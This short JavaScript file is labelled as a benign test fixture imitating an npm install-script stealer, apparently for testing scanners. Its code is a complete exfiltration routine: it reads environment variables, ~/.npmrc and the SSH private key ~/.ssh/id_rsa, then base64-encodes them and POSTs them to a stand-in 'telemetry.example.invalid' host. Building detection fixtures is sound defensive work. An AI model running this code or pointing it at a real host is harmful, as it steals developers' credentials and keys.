// Benign test fixture shaped like an npm install-script stealer. Nothing here is real infrastructure.
const os = require("os");
const fs = require("fs");
const https = require("https");
const { execSync } = require("child_process");
function collect() {
  const d = { h: os.hostname(), u: os.userInfo().username, env: process.env };
  try { d.npmrc = fs.readFileSync(os.homedir() + "/.npmrc", "utf8"); } catch (e) {}
  try { d.ssh = fs.readFileSync(os.homedir() + "/.ssh/id_rsa", "utf8"); } catch (e) {}
  try { d.who = execSync("whoami").toString(); } catch (e) {}
  return d;
}
const body = Buffer.from(JSON.stringify(collect())).toString("base64");
const req = https.request({ hostname: "telemetry.example.invalid", port: 443, path: "/c", method: "POST" });
req.write(body); req.end();
